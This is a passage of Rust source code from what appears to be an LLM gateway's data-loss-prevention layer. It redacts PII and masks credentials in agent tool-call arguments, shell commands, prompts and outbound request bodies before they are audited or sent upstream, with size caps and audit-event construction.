    }

    let mode = ctx.gateway_mode();
    let action_table = &*DLP_ACTION_TABLE;
    let mut outcome = DlpOutcome::Pass;
    for r in &results {
        let report = dlp_detector_for(ctx.dlp_scope()).scan(&r.content);
        // De-duplicate kinds so the reason string stays bounded even
        // if the same classifier fires ten times in one result.
        let mut kinds: Vec<&'static str> = report
            .findings
            .iter()
            .map(|f| f.kind.redact_tag())
            .collect();
        kinds.sort_unstable();
        kinds.dedup();

        // Track the highest finding severity seen on this result — used
        // below to consult the action table. Defaults to Low when
        // there are no findings (no-op path is still Pass).
        let highest_sev = report
            .findings
            .iter()
            .map(|f| f.severity)
            .max()
            .unwrap_or(agentum_dlp::Severity::Low);

        let reason = if kinds.is_empty() {
            String::new()
        } else {
            format!("dlp:{}", kinds.join(","))
        };
        let _result_hash = agentum_dlp::hash_bytes(r.content.as_bytes());

        // R01 §4: consult the action table up front so an observe-downgraded
        // block is audited as `would_block` on the finding's decision event.
        let block_action = if kinds.is_empty() {
            DlpSeverityAction::Warn
        } else {
            action_table.action_for(highest_sev)
        };
        let (fold_block, observe_would_block) = dlp_block_disposition(ctx, block_action);
        let finding_audit = dlp_finding_audit(ctx, observe_would_block, &reason);

        ctx.emit_tool_call_decision(&ToolCallDecisionEvent {
            tool_call_id: &r.tool_call_id,
            tool_name: "",
            // Observational: this hook never blocks on its own. Block
            // decisions live in Gate 1/2/3 upstream of here.
            allowed: true,
            // GAP 2: DLP-observational hook, not the declared-tools fence.
            // R01 §4: true when the endpoint Observe posture downgraded a
            // DLP block to this audit-only record.
            would_block: observe_would_block,
            reason: &reason,
            provider: provider.as_str(),
            streaming: false,
            mode,
            tenant_id: Some(tenant_id),
            device_id: None,
            agent_id: Some(agent_id),
            session_id: Some(session_id),
            host,
            // G2 — non-MCP observational hook; no canonical MCP attribution.
            resource: None,
            server_id: None,
            shell: finding_audit.as_ref(),
        });

        if !kinds.is_empty() {
            metrics::counter!(
                "agentum_dlp_tool_result_findings_total",
                "provider" => provider.as_str(),
            )
            .increment(kinds.len() as u64);
        }

        // Consult the action table. Emit audit regardless (already
        // done above); fold any block-worthy finding into the running
        // outcome. Outcome is the *worst* across all results on this
        // request so downstream short-circuit carries the loudest signal.
        if fold_block {
            let surface = format!("dlp:tool_result:{}", r.tool_call_id);
            outcome = fold_block_outcome(outcome, highest_sev, &kinds, surface);
        }
    }
    outcome
}

// ── Prompt-side DLP ─────────────────────────────────────────────────────
//
// Environment variable consulted at first call to set the minimum
// severity that triggers an emission. Parsed once per process. Operators
// set this to `"medium"` to widen the net to PhoneNumber / Email /
// IpAddress findings, or to `"critical"` to ONLY catch leaked
// credentials. Default is `"high"` — regulated PII (SSN, credit card)
// + all credential kinds.
const PROMPT_SEVERITY_ENV: &str = "AGENTUM_DLP_PROMPT_MIN_SEVERITY";

static PROMPT_MIN_SEVERITY: Lazy<agentum_dlp::Severity> = Lazy::new(|| {
    use agentum_dlp::Severity;
    match std::env::var(PROMPT_SEVERITY_ENV)
        .unwrap_or_default()
        .to_ascii_lowercase()
        .as_str()
    {
        "low" => Severity::Low,
        "medium" => Severity::Medium,
        "critical" => Severity::Critical,
        // Empty, "high", or anything unrecognized → default High.
        _ => Severity::High,
    }
});

/// Per-message 8 KiB cap on captured prompt body content.
/// Bytes above this fence are dropped and a `…(truncated N KB)`
/// marker is appended. Operators trade per-event size growth (events
/// can be ~16-20× larger than the hash-only events) for
/// operator visibility. The cap is the disk-pressure backstop.
const PROMPT_CAPTURE_CAP_BYTES: usize = 8 * 1024;

/// Append a truncation marker to a content string and return
/// the (truncated, marker-appended) string + the truncated flag. The
/// caller passes the already-redacted content; the cap fires AFTER
/// redaction so that `[REDACTED:…]` markers are never split across
/// the boundary. `original_size_bytes` is recorded separately on the
/// `RedactedMessage` so dashboards can see pre-cap size.
fn cap_and_mark(content: String, pre_cap_bytes: usize) -> (String, bool) {
    if content.len() <= PROMPT_CAPTURE_CAP_BYTES {
        return (content, false);
    }
    // Truncate at the cap on a UTF-8 char boundary so we never
    // produce an invalid string. `floor_char_boundary` is unstable
    // — walk back manually until we hit a valid boundary.
    let mut cut = PROMPT_CAPTURE_CAP_BYTES;
    while cut > 0 && !content.is_char_boundary(cut) {
        cut -= 1;
    }
    let mut out = String::with_capacity(cut + 32);
    out.push_str(&content[..cut]);
    let kb = pre_cap_bytes / 1024;
    out.push_str(&format!("…(truncated {kb} KB)"));
    (out, true)
}

/// R92 — `pii_kinds` tag for a command-line credential masked out of captured
/// prompt / response text (matches the `[REDACTED:credential]` marker).
const CREDENTIAL_KIND: &str = "credential";

/// R92 — the credential-shape pass only scans this much of a captured
/// message. Anything past the 8 KiB capture cap is dropped anyway; the
/// window bounds per-message work on huge prompts while still covering every
/// byte that can be shipped.
const PROMPT_CREDENTIAL_SCAN_WINDOW_BYTES: usize = 2 * PROMPT_CAPTURE_CAP_BYTES;

/// R92 — run the shell-aware credential masker over already DLP-redacted
/// capture text, then apply the 8 KiB cap. Masking runs BEFORE the cap so a
/// credential can never be split into an unmasked prefix. Returns
/// `(content, truncated, credential_masked)`.
///
/// Text longer than [`PROMPT_CREDENTIAL_SCAN_WINDOW_BYTES`] is cut to that
/// window first; the unscanned tail is never shipped — if masking shrank the
/// window below the cap, the truncation marker is appended explicitly.
fn mask_credentials_and_cap(redacted: String, pre_cap_bytes: usize) -> (String, bool, bool) {
    let mut cut = redacted.len().min(PROMPT_CREDENTIAL_SCAN_WINDOW_BYTES);
    while cut > 0 && !redacted.is_char_boundary(cut) {
        cut -= 1;
    }
    let windowed = cut < redacted.len();
    let (masked, credential) =
        crate::shell_redact::mask_prompt_credentials(redacted.get(..cut).unwrap_or(""));
    if windowed && masked.len() <= PROMPT_CAPTURE_CAP_BYTES {
        let kb = pre_cap_bytes / 1024;
        return (format!("{masked}…(truncated {kb} KB)"), true, credential);
    }
    let (content, truncated) = cap_and_mark(masked, pre_cap_bytes);
    (content, truncated, credential)
}

/// Task B: cap on the redacted shell command carried in an audit event.
/// R01 §5: raised from 2 KiB to 16 KiB — real sre-agent commands are long
/// pipelines / heredocs, and a truncated command is not auditable.
const SHELL_COMMAND_CAP_BYTES: usize = 16 * 1024;

/// R01 §5: cap on the redacted arguments JSON carried for a non-shell tool
/// call (`args_redacted`).
const TOOL_ARGS_CAP_BYTES: usize = 4 * 1024;

/// Task B: commands larger than this are not scanned at all (bounded work on
/// the hot path) and are never emitted — not even a prefix, since a secret
/// straddling any scan boundary could escape detection.
const SHELL_COMMAND_MAX_SCAN_BYTES: usize = 64 * 1024;

/// Task B: redact `text` for audit — shell-aware credential masking first
/// (`-pPW`, `-u user:pw`, URL userinfo, `--password=…`, credential headers,
/// `*PASS*=…`), then the DLP pack with the detector serving `scope` (every
/// finding, regardless of severity), then cap to [`SHELL_COMMAND_CAP_BYTES`]
/// on a char boundary. Both redaction passes run over the WHOLE (bounded)
/// text BEFORE the cap, so truncation can never split a secret into an
/// undetectable tail. Fail-closed: oversized input or a masking failure emits
/// only a placeholder.
fn redact_shell_text(scope: Option<&str>, text: &str) -> String {
    redact_text_capped(scope, text, SHELL_COMMAND_CAP_BYTES)
}

/// [`redact_shell_text`] with an explicit post-redaction `cap`.
fn redact_text_capped(scope: Option<&str>, text: &str, cap: usize) -> String {
    if text.len() > SHELL_COMMAND_MAX_SCAN_BYTES {
        return format!("[REDACTED:oversized_command:{}_bytes]", text.len());
    }
    let Some(masked) = crate::shell_redact::mask_shell_credentials(text) else {
        return "[REDACTED:command]".to_string();
    };
    let report = dlp_detector_for(scope).scan(&masked);
    let redacted = agentum_dlp::redact_in_place_snake(&masked, &report.findings);
    cap_redacted(redacted, cap)
}

/// Cut already-redacted `text` to `cap` bytes on a char boundary, appending a
/// truncation marker. The cap fires AFTER redaction so a `[REDACTED:…]` marker
/// is never split and a secret can never straddle the cut undetected.
fn cap_redacted(text: String, cap: usize) -> String {
    if text.len() <= cap {
        return text;
    }
    let mut cut = cap;
    while cut > 0 && !text.is_char_boundary(cut) {
        cut -= 1;
    }
    let mut out = String::with_capacity(cut + 16);
    out.push_str(&text[..cut]);
    out.push_str(TRUNCATION_MARKER);
    out
}

/// Marker substituted for the value of a credential-named JSON key.
const CREDENTIAL_VALUE_MARKER: &str = "[REDACTED:credential]";

/// R01 §5: JSON keys whose VALUE is masked wholesale regardless of its shape
/// (case-insensitive substring match — over-masking is the safe bias).
fn is_credential_key(key: &str) -> bool {
    const NEEDLES: &[&str] = &[
        "password",
        "passwd",
        "passphrase",
        "secret",
        "token",
        "api_key",
        "apikey",
        "api-key",
        "authorization",
        "credential",
        "private_key",
        "privatekey",
        "access_key",
        "cookie",
        "bearer",
        "signature",
        "session_id",
        "sessionid",
    ];
    let k = key.to_ascii_lowercase();
    NEEDLES.iter().any(|n| k.contains(n))
}

/// Mask one string leaf: shell-aware credential masking, then the DLP pack.
fn redact_json_leaf(scope: Option<&str>, text: &str) -> String {
    let Some(masked) = crate::shell_redact::mask_shell_credentials(text) else {
        return "[REDACTED:value]".to_string();
    };
    let report = dlp_detector_for(scope).scan(&masked);
    agentum_dlp::redact_in_place_snake(&masked, &report.findings)
}

fn redact_args_value(scope: Option<&str>, value: &mut serde_json::Value) {
    match value {
        serde_json::Value::Object(map) => {
            for (key, child) in map.iter_mut() {
                if is_credential_key(key) {
                    *child = serde_json::Value::String(CREDENTIAL_VALUE_MARKER.to_string());
                } else {
                    redact_args_value(scope, child);
                }
            }
        }
        serde_json::Value::Array(items) => {
            for item in items.iter_mut() {
                redact_args_value(scope, item);
            }
        }
        serde_json::Value::String(text) => {
            *text = redact_json_leaf(scope, text);
        }
        _ => {}
    }
}

/// R01 §5: the audit projection of a non-shell tool call's arguments JSON —
/// credential-named keys' values replaced wholesale, every string leaf
/// credential-masked + DLP-redacted, then re-serialized and capped at
/// [`TOOL_ARGS_CAP_BYTES`] (cap AFTER redaction). NEVER the raw arguments.
/// Arguments larger than [`SHELL_COMMAND_MAX_SCAN_BYTES`] are not scanned and
/// emit only a size placeholder; non-JSON arguments fall back to the textual
/// shell redaction.
fn redact_tool_args(scope: Option<&str>, args: &str) -> String {
    if args.len() > SHELL_COMMAND_MAX_SCAN_BYTES {
        return format!("[REDACTED:oversized_args:{}_bytes]", args.len());
    }
    match serde_json::from_str::<serde_json::Value>(args) {
        Ok(mut value) => {
            redact_args_value(scope, &mut value);
            cap_redacted(value.to_string(), TOOL_ARGS_CAP_BYTES)
        }
        Err(_) => redact_text_capped(scope, args, TOOL_ARGS_CAP_BYTES),
    }
}

/// R01 §4/§5: the audit view of one finished tool-call decision, carried on
/// [`ToolCallDecisionEvent::shell`].
///
/// - Shell calls: [`shell_call_audit`] (every sub-action + redacted command),
///   as before.
/// - Hosts reporting an endpoint posture
///   ([`MitmContext::enforcement_posture`]): the `posture` label; the
///   `would_deny_reason` of an observe-softened call; and, for non-shell tool
///   calls, `args_redacted` ([`redact_tool_args`]).
///
/// `None` only when there is nothing to carry (cloud gateway, non-shell tool)
/// — byte-for-byte the pre-R01 behaviour for those hosts. (`arg_rule_warn`
/// stays empty: Gate 3, which set it, was deleted — R23 §8.1.)
fn tool_call_audit<C: MitmContext>(
    ctx: &C,
    d: &agentum_llm_filter::ToolCallDecision,
) -> Option<ShellCallAudit> {
    let posture = ctx.enforcement_posture();
    let shell = d
        .shell
        .as_ref()
        .map(|e| shell_call_audit(ctx.dlp_scope(), e));
    if posture.is_none() {
        return shell;
    }
    let mut audit = shell.unwrap_or_default();
    if let Some(p) = posture {
        // A softened call was decided under observe even if the live posture
        // has since flipped (TTL reversion mid-response): trust the decision.
        let label = if d.would_block {
            EnforcementPosture::Observe.as_str()
        } else {
            p.as_str()
        };
        audit = audit.with_posture(Some(label));
        if d.shell.is_none() {
            audit = audit
                .with_args_redacted(Some(redact_tool_args(
                    ctx.dlp_scope(),
                    &d.tool_call.arguments,
                )))
                .with_facts(tool_call_facts(
                    ctx.dlp_scope(),
                    &d.tool_call.name,
                    &d.tool_call.arguments,
                ));
        }
    }
    if d.would_block {
        audit = audit.with_would_deny_reason(Some(would_deny_reason_of(d.reason.as_deref())));
    }
    Some(audit)
}

/// R01 §5: cap on one sub-action's redacted `facts` projection.
const FACTS_ITEM_CAP_BYTES: usize = 4 * 1024;

/// R01 §5: cap on the sum of every sub-action's `facts` in one event.
const FACTS_EVENT_CAP_BYTES: usize = 32 * 1024;

/// R01 §5: cap on one sub-action's `segment_redacted`.
const SEGMENT_CAP_BYTES: usize = 512;

/// Marker [`cap_redacted`] appends when it cuts.
const TRUNCATION_MARKER: &str = "…(truncated)";

/// R01 §5: one segment, credential-masked + DLP-redacted, then cut so the
/// result INCLUDING the truncation marker is at most [`SEGMENT_CAP_BYTES`].
fn redact_segment(scope: Option<&str>, segment: &str) -> String {
    let redacted = redact_text_capped(scope, segment, SHELL_COMMAND_MAX_SCAN_BYTES);
    if redacted.len() <= SEGMENT_CAP_BYTES {
        return redacted;
    }
    cap_redacted(redacted, SEGMENT_CAP_BYTES - TRUNCATION_MARKER.len())
}

/// Context keys that carry raw command text. The analyzer's audit projection
/// already omits them; they are dropped again here so a projection can never
/// smuggle raw text into an event.
const RAW_TEXT_FACT_KEYS: &[&str] = &["command", "segment"];

/// R01 §5: redact a facts projection in place — EVERY string leaf (set
/// elements, `args`, paths, hosts, `opts` values, …) goes through the same
/// shell-aware credential masker + DLP pack as `command_redacted`. Unlike
/// [`redact_args_value`], keys are NOT matched against credential names:
/// facts keys are a fixed schema (`kube.credential_override`,
/// `aws.secret_access`, … are booleans that must keep their type).
fn redact_facts_value(scope: Option<&str>, value: &mut serde_json::Value) {
    match value {
        serde_json::Value::Object(map) => {
            for child in map.values_mut() {
                redact_facts_value(scope, child);
            }
        }
        serde_json::Value::Array(items) => {
            for item in items.iter_mut() {
                redact_facts_value(scope, item);
            }
        }
        serde_json::Value::String(text) => {
            *text = redact_json_leaf(scope, text);
        }
        _ => {}
    }
}

/// Redacted copy of one facts projection without raw-text keys; `None` for a
/// null / non-object projection (a v1 evaluation carries no facts).
fn redacted_facts(scope: Option<&str>, facts: &serde_json::Value) -> Option<serde_json::Value> {
    let mut v = facts.clone();
    let map = v.as_object_mut()?;
    for k in RAW_TEXT_FACT_KEYS {
        map.remove(*k);
    }
    redact_facts_value(scope, &mut v);
    Some(v)
}

/// Apply the per-item cap and the remaining per-event `budget` to one
/// redacted projection. Over a cap the projection is replaced by a marker
/// object `{"truncated": "item_cap"|"event_cap", "bytes": N}` that keeps the
/// identity keys (`kind`, `bin`, `verb`, `origin`, `floor`, `reasons`) when
/// they still fit; when not even the bare marker fits the event budget the
/// facts are omitted. The budget is charged for whatever is kept.
fn cap_facts(v: serde_json::Value, budget: &mut usize) -> Option<serde_json::Value> {
    let len = v.to_string().len();
    if len <= FACTS_ITEM_CAP_BYTES && len <= *budget {
        *budget -= len;
        return Some(v);
    }
    let why = if len > FACTS_ITEM_CAP_BYTES {
        "item_cap"
    } else {
        "event_cap"
    };
    let bare = serde_json::json!({ "truncated": why, "bytes": len });
    let mut marker = bare.clone();
    if let (Some(src), Some(dst)) = (v.as_object(), marker.as_object_mut()) {
        for k in ["kind", "bin", "verb", "origin", "floor", "reasons"] {
            if let Some(x) = src.get(k) {
                dst.insert(k.to_string(), x.clone());
            }
        }
    }
    for candidate in [marker, bare] {
        let n = candidate.to_string().len();
        if n <= FACTS_ITEM_CAP_BYTES && n <= *budget {
            *budget -= n;
            return Some(candidate);
        }
    }
    None
}

/// R01 §5: the redacted `files` / `net` facets of a NON-shell tool call's
/// Cedar context ([`agentum_llm_filter::tool_call_context`], the context the
/// endpoint Gate-2 evaluates it with), capped at [`FACTS_ITEM_CAP_BYTES`].
/// `None` for arguments over the scan ceiling (bounded hot-path work).
fn tool_call_facts(scope: Option<&str>, tool: &str, args: &str) -> Option<serde_json::Value> {
    if args.len() > SHELL_COMMAND_MAX_SCAN_BYTES {
        return None;
    }
    let ctx = agentum_llm_filter::tool_call_context(tool, args);
    let mut v = serde_json::json!({
        "files": ctx.get("files").cloned().unwrap_or(serde_json::Value::Null),
        "net": ctx.get("net").cloned().unwrap_or(serde_json::Value::Null),
    });
    redact_facts_value(scope, &mut v);
    let mut budget = FACTS_ITEM_CAP_BYTES;
    cap_facts(v, &mut budget)
}

/// Task B: project a Gate-2 [`agentum_llm_filter::ShellEvaluation`] into the
/// audit view carried on [`ToolCallDecisionEvent::shell`]: every evaluated
/// sub-action plus the command and unanalyzable reason, both DLP-redacted via
/// the detector serving `scope` (`MitmContext::dlp_scope`). This is the ONLY
/// place the raw command is read for audit.
///
/// R01 §5: each sub-action of a v2 evaluation also carries its request
/// `kind`, `origin`, `via`, `remote_via`, its redacted `facts` (the context
/// audit projection through the same credential masker + DLP pack, ≤ 4 KiB
/// per item and ≤ 32 KiB per event) and its `segment_redacted` (≤ 512 B);
/// the event carries the `@unanalyzable` reason codes. A v1 evaluation (no
/// facts) projects exactly as before.
pub fn shell_call_audit(
    scope: Option<&str>,
    eval: &agentum_llm_filter::ShellEvaluation,
) -> ShellCallAudit {
    use agentum_audit_endpoint::endpoint::{Decision, ShellSubActionRecord};
    let mut budget = FACTS_EVENT_CAP_BYTES;
    let records = eval
        .sub_actions
        .iter()
        .enumerate()
        .map(|(i, s)| {
            let mut rec = ShellSubActionRecord {
                action: s.action.clone(),
                decision: match s.decision {
                    agentum_llm_filter::SubActionDecision::Allow => Decision::Allow,
                    agentum_llm_filter::SubActionDecision::Deny => Decision::Deny,
                },
                forbid: s.forbid,
                ..Default::default()
            };
            if let Some(sf) = eval.facts.get(i) {
                if let Some(facts) = redacted_facts(scope, &sf.facts) {
                    rec.kind = sf.kind.as_str().to_string();
                    rec.origin = sf.origin.clone();
                    rec.via = sf.via.clone();
                    rec.remote_via = sf.remote_via.clone();
                    rec.facts = cap_facts(facts, &mut budget);
                    if !sf.segment.is_empty() {
                        rec.segment_redacted = Some(redact_segment(scope, &sf.segment));
                    }
                }
            }
            rec
        })
        .collect();
    ShellCallAudit::new(
        records,
        eval.raw_command().map(|c| redact_shell_text(scope, c)),
        eval.unanalyzable_reason
            .as_deref()
            .map(|r| redact_shell_text(scope, r)),
    )
    .with_unanalyzable_reasons(eval.reasons.clone())
}

/// Build one [`RedactedMessage`] from an extracted prompt message:
/// inline-redact every detected PII span (regardless of severity
/// threshold — we never ship raw PII), apply the 8 KB cap, and collect
/// the deduplicated snake-case PII kinds. The DLP scan is supplied by
/// the caller so the report can be reused for the severity-threshold
/// (`PromptDlpFinding`) path without re-scanning.
///
/// Factored out of [`scan_request_prompts`] /
/// [`scan_request_prompts_with_truncation`] (which both built this shape
/// inline, byte-identically) so the return-variant
/// [`redact_request_messages`] reuses the exact same redaction without
/// duplicating the regex/cap logic. Behaviour-preserving for the
/// existing emit callers.
fn redact_one_message(
    role: &str,
    index: u32,
    text: &str,
    report: &agentum_dlp::ScanReport,
) -> RedactedMessage {
    let pre_cap_len = text.len();
    // Inline-redact every detected span (regardless of severity
    // threshold) so we never ship raw PII even when the operator's
    // PROMPT_MIN_SEVERITY is set high.
    let redacted = agentum_dlp::redact_in_place_snake(text, &report.findings);
    // R92 — then mask command-line credential shapes the DLP pack cannot see
    // (`mysql -pPW`, `curl -u user:PW`, URL userinfo, `PGPASSWORD=…`, …),
    // then cap.
    let (content, truncated, credential) = mask_credentials_and_cap(redacted, pre_cap_len);
    // Snake-case kinds for the captured event (matches the serde
    // `rename_all = "snake_case"` taxonomy and the marker tags inside
    // `content`).
    let mut snake_kinds: Vec<String> = report
        .findings
        .iter()
        .map(|f| f.kind.snake_tag().to_string())
        .collect();
    if credential {
        snake_kinds.push(CREDENTIAL_KIND.to_string());
    }
    snake_kinds.sort();
    snake_kinds.dedup();
    RedactedMessage {
        role: role.to_string(),
        message_index: index,
        content,
        original_size_bytes: pre_cap_len as u32,
        truncated,
        pii_kinds: snake_kinds,
    }
}

/// R22 (eP0b) — extract + PII-redact the REQUEST prompt messages from an
/// LLM request body and RETURN them, instead of emitting them through the
/// endpoint `audit_endpoint::try_emit` pipeline that
/// [`scan_request_prompts`] uses.
///
/// The R22 LLM reverse-proxy plane (`agentum-pdp`) ships audit via its own
/// buffered `AuditShipper` → `POST /api/v1/audit/ingest/batch`, NOT the
/// endpoint Shield pipeline. So it cannot reuse `scan_request_prompts`'
/// emit seam; it needs the masked messages handed back so it can attach
/// them to the `llm_call` event it already ships. This helper performs the
/// SAME provider-aware message extraction (`extract_prompt_messages`) + the
/// SAME per-message PII redaction + 8 KB cap as `scan_request_prompts`
/// (via the shared [`redact_one_message`]), but returns the masked
/// messages rather than emitting.
///
/// Returns `None` when:
/// * `mode` is [`PromptCaptureMode::None`] (capture suppressed — the floor
///   clamp to `Redacted` is the caller's concern; here `None` means "don't
///   capture"),
/// * the body isn't valid UTF-8 / JSON,
/// * no prompt messages were extracted, or
/// * every extracted message was empty.
///
/// `content` is always redacted regardless of `mode` (`Raw` still ships
/// redacted content until segment encryption lands — same contract as
/// [`PromptRetention::Raw`]). Pure CPU on the already-buffered body; no
/// I/O, no blocking — safe to call inline on the proxy path.
pub fn redact_request_messages(
    provider: LlmProvider,
    request_body: &[u8],
    mode: PromptCaptureMode,
) -> Option<Vec<RedactedMessage>> {
    // DLP-2: unscoped entry point, preserved verbatim so the cloud-gateway and
    // endpoint shield-proxy callers are untouched and keep using the process-wide
    // detector. Multi-tenant hosts call `redact_request_messages_scoped`.
    redact_request_messages_scoped(provider, request_body, mode, None)
}

/// DLP-2 — as [`redact_request_messages`], but resolving DLP patterns for a
/// specific tenant scope (see [`install_dlp_detectors_by_scope`]).
pub fn redact_request_messages_scoped(
    provider: LlmProvider,
    request_body: &[u8],
    mode: PromptCaptureMode,
    scope: Option<&str>,
) -> Option<Vec<RedactedMessage>> {
    if matches!(mode, PromptCaptureMode::None) {
        return None;
    }
    let body_str = std::str::from_utf8(request_body).ok()?;
    let parsed: serde_json::Value = serde_json::from_str(body_str).ok()?;
    let messages = agentum_llm_filter::provider::extract_prompt_messages(provider, &parsed);
    if messages.is_empty() {
        return None;
    }
    let mut captured: Vec<RedactedMessage> = Vec::with_capacity(messages.len());
    for m in &messages {
        if m.text.is_empty() {
            continue;
        }
        let report = dlp_detector_for(scope).scan(&m.text);
        captured.push(redact_one_message(&m.role, m.index, &m.text, &report));
    }
    if captured.is_empty() {
        None
    } else {
        Some(captured)
    }
}

/// SEAM-2 (PII egress masking) — DLP-redact one string value IN PLACE, returning
/// the redacted string when at least one PII span was found, else `None`.
///
/// Reuses the SAME [`DLP_DETECTOR`] `.scan` + [`agentum_dlp::redact_in_place_snake`]
/// path as the audit-copy masking ([`redact_one_message`]), so the LLM egress
/// sees byte-identical redaction to what the audit store records. Raw PII spans
/// are replaced with `[REDACTED:kind]` markers; every other byte is preserved,
/// so a string leaf stays a valid JSON string after re-serialization (the marker
/// carries no quotes / braces). `None` when the value is PII-free (nothing to
/// change), so the caller can track whether the body was actually rewritten.
fn redact_string_leaf_egress(text: &str, scope: Option<&str>) -> Option<String> {
    if text.is_empty() {
        return None;
    }
    let report = dlp_detector_for(scope).scan(text);
    if report.findings.is_empty() {
        return None;
    }
    Some(agentum_dlp::redact_in_place_snake(text, &report.findings))
}

/// SEAM-2 (PII egress masking) — walk a `serde_json::Value` in place and
/// DLP-redact every user-content-bearing string leaf, returning `true` when any
/// span was redacted.
///
/// This is a structural walk over the LLM request shapes R22 forwards:
/// * `messages[].content` — string, OR an array of typed content blocks whose
///   `text` / `content` string fields carry user text (OpenAI parts, Anthropic
///   `text` blocks, tool_result `content`).
/// * `messages[].tool_calls[].function.arguments` — the JSON-encoded tool-arg
///   string (redacted as plain text; PII spans inside it become markers, the
///   outer value stays a valid JSON string — see the tool-arg caveat in the
///   function docs on [`redact_egress_body`]).
/// * Anthropic tool_use `input` object (nested string values).
/// * Gemini `contents[].parts[].text`.
/// * OpenAI Responses `input[].content[].text` + top-level `instructions`.
///
/// The walk is deliberately GENERIC: it redacts any string value found under a
/// `content` / `text` / `arguments` / `input` key at any depth, plus top-level
/// `instructions`. This over-covers rather than under-covers — the safe bias for
/// egress protection — while never touching structural / control keys (`role`,
/// `type`, `model`, `name`, ids), so it cannot corrupt the request envelope.
fn redact_json_egress(value: &mut serde_json::Value, redacted: &mut bool, scope: Option<&str>) {
    match value {
        serde_json::Value::Object(map) => {
            for (key, child) in map.iter_mut() {
                let is_content_key = matches!(
                    key.as_str(),
                    "content" | "text" | "arguments" | "input" | "instructions" | "output"
                );
                match child {
                    serde_json::Value::String(s) if is_content_key => {
                        if let Some(new) = redact_string_leaf_egress(s, scope) {
                            *s = new;
                            *redacted = true;
                        }
                    }
                    // Recurse into nested objects/arrays regardless of key so
                    // array-of-blocks content + nested tool_use `input` objects
                    // are covered.
                    other => redact_json_egress(other, redacted, scope),
                }
            }
        }
        serde_json::Value::Array(arr) => {
            for item in arr.iter_mut() {
                redact_json_egress(item, redacted, scope);
            }
        }
        _ => {}
    }
}

/// SEAM-2 (PII egress masking) — DLP-redact PII from an OUTBOUND LLM request
/// body BEFORE it is proxied upstream, so a third-party LLM (e.g. DeepSeek)
/// receives redacted PII rather than the raw prompt.
///
/// This is the egress counterpart to [`redact_request_messages`] (which produces
/// the masked AUDIT copy): it reuses the EXACT same [`DLP_DETECTOR`] +
/// `redact_in_place_snake` path so the value the LLM sees is byte-consistent with
/// what the audit store records. Every user-content-bearing string leaf
/// (`messages[].content`, tool/function `arguments`, tool_use `input`, Gemini
/// `parts[].text`, OpenAI Responses `input`/`instructions`) has its PII spans
/// replaced with `[REDACTED:kind]` markers; structural keys are never touched.
///
/// Returns `Some(new_bytes)` when the body was valid UTF-8 JSON AND at least one
/// PII span was redacted; `None` otherwise (not JSON, or PII-free) so the caller
/// forwards the ORIGINAL bytes unchanged — fail-safe, never corrupts a body the
/// walker doesn't understand.
///
/// **Tool-arg correctness caveat:** `function.arguments` is itself a
/// JSON-encoded string. We redact PII spans WITHIN that string as plain text, so
/// the outer envelope value stays a valid JSON string (markers carry no quotes /
/// braces). The inner JSON usually stays parseable too since only the PII
/// substring changes; in the rare case a PII pattern straddles JSON punctuation
/// inside the arg blob the inner parse could shift — this is the accepted
/// trade-off for not leaking PII to the LLM, and it is the SAME redaction the
/// audit `tool_sequence` masking already applies, so behaviour is consistent.
pub fn redact_egress_body(request_body: &[u8], scope: Option<&str>) -> Option<Vec<u8>> {
    let body_str = std::str::from_utf8(request_body).ok()?;
    let mut parsed: serde_json::Value = serde_json::from_str(body_str).ok()?;
    let mut redacted = false;
    redact_json_egress(&mut parsed, &mut redacted, scope);
    if !redacted {
        return None;
    }
    serde_json::to_vec(&parsed).ok()
}

/// eP1d — DLP-mask one tool call's raw argument JSON for the governed-turn
/// behavior dataset (`tool_sequence`). Reuses the SAME DLP path the request /
/// response masking uses ([`DLP_DETECTOR`] `.scan` + [`agentum_dlp::redact_in_place_snake`]),
/// so a captured tool-arg is masked byte-identically to a captured prompt
/// message. Returns `(args_masked, args_pii_kinds)`: the redacted argument
/// string (raw PII spans replaced with `[KIND]` markers) and the deduplicated
/// snake-case PII kinds detected. `tool_name` / `tool_call_id` are NOT PII and
/// are passed through by the caller. Pure CPU on already-buffered bytes; safe
/// to call inline on the proxy path.
pub fn mask_tool_call_args(args: &str, scope: Option<&str>) -> (String, Vec<String>) {
    let report = dlp_detector_for(scope).scan(args);
    let masked = agentum_dlp::redact_in_place_snake(args, &report.findings);
    let mut kinds: Vec<String> = report
        .findings
        .iter()
        .map(|f| f.kind.snake_tag().to_string())
        .collect();
    kinds.sort();
    kinds.dedup();
    (masked, kinds)
}

/// eP1d — build the masked `tool_sequence` JSON array for the GovernedTurnRecord
/// behavior dataset. Each input tuple is `(tool_call_id, tool_name, raw_args,
/// allowed, would_block, reason)`; the raw args are DLP-masked via
/// [`mask_tool_call_args`] before they leave this crate, so the proxy never
/// ships unredacted tool arguments. Per-item shape (positional `index` assigned
/// from iteration order): `{index, tool_call_id, tool_name, args_masked,
/// args_pii_kinds, allowed, would_block, reason}`. `reason` serializes as JSON
/// `null` when `None`. Returns an empty array when `calls` is empty — the caller
/// decides whether to attach it.
///
/// GOVERNED-CAPABILITY-LIFECYCLE Phase A.3 (GAP 2): `would_block` carries the
/// observe-mode would-deny signal per tool (previously dropped here), so the
/// behavior dataset surfaces learning-mode would-denies alongside the audit row.
///
/// Lives in `agentum-mitm-core` (the masking home) so BOTH the streaming and
/// non-streaming R22 paths reuse one masking primitive; the crate stays
/// dep-clean (no cloud / `agentum-authz` deps — only the existing `agentum_dlp`).
pub fn build_tool_sequence<'a, I>(scope: Option<&str>, calls: I) -> serde_json::Value
where
    I: IntoIterator<Item = (&'a str, &'a str, &'a str, bool, bool, Option<&'a str>)>,
{
    let items: Vec<serde_json::Value> = calls
        .into_iter()
        .enumerate()
        .map(
            |(index, (tool_call_id, tool_name, raw_args, allowed, would_block, reason))| {
                let (args_masked, args_pii_kinds) = mask_tool_call_args(raw_args, scope);
                serde_json::json!({
                    "index": index,
                    "tool_call_id": tool_call_id,
                    "tool_name": tool_name,
                    "args_masked": args_masked,
                    "args_pii_kinds": args_pii_kinds,
                    "allowed": allowed,
                    "would_block": would_block,
                    "reason": reason,
                })
            },
        )
        .collect();
    serde_json::Value::Array(items)
}

/// eP1e — DLP-mask the model→agent RESPONSE text for the governed-turn behavior
/// dataset (`response_messages`). Reuses the SAME DLP path as
/// [`mask_tool_call_args`] / [`redact_one_message`] ([`DLP_DETECTOR`] `.scan` +
/// [`agentum_dlp::redact_in_place_snake`] + `snake_tag()` dedup) so a captured
/// response is masked byte-identically to a captured prompt message, then
/// applies the SAME 8 KiB cap ([`cap_and_mark`]) so a huge response is
/// truncated + marked, never shipped whole. Returns `(masked_text, pii_kinds)`:
